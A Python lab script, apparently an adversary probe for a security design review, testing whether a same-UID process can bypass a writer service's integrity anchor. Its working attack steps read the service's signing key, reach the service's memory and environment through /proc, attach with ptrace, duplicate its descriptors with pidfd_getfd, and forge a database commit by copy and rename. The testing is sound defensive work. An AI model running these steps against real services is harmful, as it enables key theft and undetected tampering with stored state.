"""Adversary probes of the ADR-003 item 3 lab: a process with the SAME UID, GID and groups as the
writer service, started through any other path (su, cron, a second unit, a shell).

It brings its own copy of the research legacy API (state_store.StateStore.apply). The writer
distribution does not contain that module, but an attacker is not limited to the distribution;
this is why the import closure alone cannot close the bypass and the OS policy has to.

Every probe reports {"ok": bool, "errno": name or null, "detail": str}. "ok" means the attack
step succeeded. Run as:  python -I -B lab_adversary.py '<json spec>'

Release decision: NO-GO. Synthetic data only.
"""
from __future__ import annotations

import ctypes
import errno
import json
import os
from pathlib import Path
import sys

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))   # root-owned staging directory with the legacy modules

PTRACE_SEIZE = 0x4206
SYS_PIDFD_GETFD = 438           # same number on x86_64 and the asm-generic table (aarch64)


def result(ok, exc=None, detail=''):
    name = None
    if isinstance(exc, OSError) and exc.errno is not None:
        name = errno.errorcode.get(exc.errno, str(exc.errno))
    elif exc is not None:
        name = type(exc).__name__
        detail = detail or str(exc)[:200]
    return {'ok': ok, 'errno': name, 'detail': detail}


def first(routes, fn):
    """Try each (label, args) route; return the first success, else the last failure."""
    last = result(False, detail='no route')
    tried = {}
    for label, args in routes:
        try:
            detail = fn(*args)
            out = result(True, detail=f'{label}: {detail}')
            out['tried'] = tried | {label: 'ok'}
            return out
        except Exception as exc:  # noqa: BLE001 - every failure mode is a probe outcome
            last = result(False, exc, detail=f'{label}')
            tried[label] = last['errno']
    last['tried'] = tried
    return last


def open_rw(path):
    fd = os.open(path, os.O_RDWR)
    os.close(fd)
    return 'opened read-write'


def read_key(path):
    with open(path, 'rb') as fh:
        data = fh.read()
    return f'{len(data)} key bytes'


def legacy_commit(db, key_path):
    import state_store   # research v0.7.22, the legacy direct-write API
    with open(key_path, 'rb') as fh:
        key = fh.read()
    store = state_store.StateStore(db, key=key, journal_mode='DELETE')
    proposal, _ = state_store.prepare_update(store, b'forged by a same-UID process, no anchor intent')
    receipt = store.apply(proposal)
    return f'committed version {receipt.version} without an anchor intent'


def legacy_commit_copy_replace(db, key_path):
    """The same bypass through /proc/<pid>/root. SQLite canonicalises a path by following
    symlinks, and /proc/<pid>/root reads as "/", so it would open the adversary's own view of the
    path (an empty mount point). The adversary does not need SQLite for the path: it copies the
    database out, commits with the legacy API on the copy, and renames the result into place
    inside the writer's directory (same mount, so rename(2) is atomic)."""
    import shutil
    import tempfile
    import state_store
    with open(key_path, 'rb') as fh:
        key = fh.read()
    work = tempfile.mkdtemp(prefix='eq3-adv-')
    try:
        copy = os.path.join(work, 'db.sqlite')
        shutil.copyfile(db, copy)
        store = state_store.StateStore(copy, key=key, journal_mode='DELETE')
        proposal, _ = state_store.prepare_update(store, b'forged by a same-UID process, no anchor intent')
        receipt = store.apply(proposal)
        del store
        staged = os.path.join(os.path.dirname(db), '.eq3-adv.tmp')
        shutil.copyfile(copy, staged)
        os.replace(staged, db)
    finally:
        shutil.rmtree(work, ignore_errors=True)
    return f'committed version {receipt.version} without an anchor intent (copy, legacy apply, rename in place)'


def proc_fd_reopen(pid):
    base = f'/proc/{pid}/fd'
    for name in sorted(os.listdir(base), key=int):
        target = os.readlink(f'{base}/{name}')
        if target.endswith('db.sqlite'):
            return open_rw(f'{base}/{name}') + f' via fd {name} -> {target}'
    raise FileNotFoundError(errno.ENOENT, 'no database descriptor open in the writer')


def ptrace_seize(pid):
    libc = ctypes.CDLL(None, use_errno=True)
    libc.ptrace.restype = ctypes.c_long
    libc.ptrace.argtypes = (ctypes.c_long, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p)
    if libc.ptrace(PTRACE_SEIZE, pid, None, None) != 0:
        err = ctypes.get_errno()
        raise OSError(err, os.strerror(err))
    return 'attached (full control of the writer: memory, registers, key)'   # detached at exit


def pidfd_getfd(pid):
    libc = ctypes.CDLL(None, use_errno=True)
    libc.syscall.restype = ctypes.c_long
    pidfd = os.pidfd_open(pid)
    try:
        last = 0
        for target in range(0, 64):
            fd = libc.syscall(SYS_PIDFD_GETFD, pidfd, target, 0)
            if fd >= 0:
                link = os.readlink(f'/proc/self/fd/{fd}')
                os.close(fd)
                return f'duplicated writer fd {target} -> {link}'
            last = ctypes.get_errno()
            if last == errno.EPERM:
                break
        raise OSError(last, os.strerror(last))
    finally:
        os.close(pidfd)


def read_file(path):
    with open(path, 'rb') as fh:
        return f'{len(fh.read(4096))} bytes'


def open_ro(path):
    fd = os.open(path, os.O_RDONLY)
    os.close(fd)
    return 'opened'


def rpc_status(sock):
    import eq3_wire
    reply = eq3_wire.client_request(sock, op=eq3_wire.STATUS)
    return f'answered: {reply}'


def signal_zero(pid):
    os.kill(pid, 0)
    return 'may send signals (availability: SIGKILL would stop the writer)'


def main(spec):
    pid = spec['pid']
    proc_root = f'/proc/{pid}/root'
    db_routes = [(f'path:{p}', (p,)) for p in spec['db_paths']]
    key_routes = [(f'path:{p}', (p,)) for p in spec['key_paths']]
    commit_routes = [(f'path:{d}', (d, k)) for d, k in zip(spec['db_paths'], spec['key_paths'])]
    commit_routes.append(('proc_root', (proc_root + spec['inside_db'], proc_root + spec['inside_key'])))
    probes = {
        'db_open_rw': first(db_routes, open_rw),
        'key_read': first(key_routes, read_key),
        'proc_fd_list': first([('listdir', (f'/proc/{pid}/fd',))], lambda p: f'{len(os.listdir(p))} fds'),
        'proc_fd_reopen_db': first([('fd', (pid,))], proc_fd_reopen),
        'proc_root_db_open_rw': first([('proc_root', (proc_root + spec['inside_db'],))], open_rw),
        'proc_mem_open': first([('mem', (f'/proc/{pid}/mem',))], open_ro),
        'proc_environ_read': first([('environ', (f'/proc/{pid}/environ',))], read_file),
        'ptrace_seize': first([('seize', (pid,))], ptrace_seize),
        'pidfd_getfd': first([('pidfd', (pid,))], pidfd_getfd),
        'signal_zero': first([('kill0', (pid,))], signal_zero),
        'rpc_status_as_service_uid': first([('socket', (spec['socket'],))], rpc_status),
    }
    # last, because it changes the state: the actual bypass of the anchor
    probes['legacy_commit'] = first(commit_routes, legacy_commit)
    if not probes['legacy_commit']['ok']:
        # routes into the writer's mount namespace, where SQLite cannot follow the path itself
        tried = probes['legacy_commit']['tried']
        probes['legacy_commit'] = first([('proc_root_copy_replace', commit_routes[-1][1])],
                                        legacy_commit_copy_replace)
        probes['legacy_commit']['tried'] = tried | probes['legacy_commit']['tried']
    return {'identity': {'uid': os.getuid(), 'gid': os.getgid(), 'groups': sorted(os.getgroups())},
            'probes': probes}


if __name__ == '__main__':
    print(json.dumps(main(json.loads(sys.argv[1])), sort_keys=True))
